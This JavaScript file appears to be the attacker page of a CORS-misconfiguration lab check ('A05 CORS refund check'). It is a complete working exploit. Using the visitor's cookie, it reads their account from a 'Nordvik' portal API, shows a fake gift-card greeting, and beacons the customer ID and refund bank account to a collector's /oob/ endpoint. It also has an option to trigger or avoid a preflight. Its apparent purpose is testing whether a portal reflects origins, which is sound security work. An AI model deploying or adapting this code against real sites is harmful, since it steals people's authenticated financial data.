/* global document, fetch, location, navigator, HTMLElement */
// The A05 CORS refund check (cors-reflect-origin): the page reads the visitor's Nordvik account from the
// portal's API with the visitor's own cookie (credentials: "include"), greets them with it and sends it home to
// the collector's /oob/ (shown on loot/oob). data-preflight="yes" adds a header that makes the browser ask the
// portal first (an OPTIONS preflight); "no" sends a simple request that needs no preflight. Text only, never markup.
(() => {
  const main = document.querySelector("main[data-api]");
  const out = document.getElementById("refund");
  if (!(main instanceof HTMLElement) || !out) return;
  const mode = main.dataset["mode"] ?? "";
  const headers = main.dataset["preflight"] === "yes" ? { "X-Requested-With": "XMLHttpRequest" } : {};
  const fail = () => {
    out.textContent = "We could not reach your Nordvik account.";
  };
  fetch(main.dataset["api"] ?? "", { credentials: "include", headers })
    .then((res) => (res.ok ? res.json() : Promise.reject(new Error(`answered ${res.status}`))))
    .then((account) => {
      const { customer, name, refundAccount } = account ?? {};
      if (typeof customer !== "string" || typeof name !== "string" || typeof refundAccount !== "string") return fail();
      out.textContent = "Hi " + name + "! Your refunds go to " + refundAccount + ". Your gift card is on its way.";
      navigator.sendBeacon(location.origin + "/oob/" + mode + "/refund/" + encodeURIComponent(customer) + "/" + encodeURIComponent(refundAccount.replace(/\s+/g, "")));
    })
    .catch(fail);
})();
